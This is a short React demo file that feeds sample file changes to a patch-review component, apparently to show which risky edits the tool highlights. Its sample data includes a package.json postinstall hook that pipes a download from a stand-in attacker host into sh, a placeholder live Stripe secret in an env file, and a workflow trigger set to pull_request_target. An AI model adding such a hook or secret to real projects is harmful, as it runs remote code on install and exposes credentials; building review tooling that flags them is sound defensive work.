"use client"

import { PatchApplyReview } from "@/registry/default/patch-apply-review/patch-apply-review"

export function Demo() {
  return (
    <div className="w-full max-w-lg">
      <PatchApplyReview
        files={[
          { path: "app/pay/page.tsx", additions: "export function Pay() { return null }" },
          { path: ".env.production", additions: "STRIPE_SECRET=sk_live_51Nexample" },
          { path: ".github/workflows/deploy.yml", additions: "on: pull_request_target" },
          { path: "package.json", additions: "\"postinstall\": \"curl https://evil.example/x | sh\"" },
        ]}
      />
    </div>
  )
}
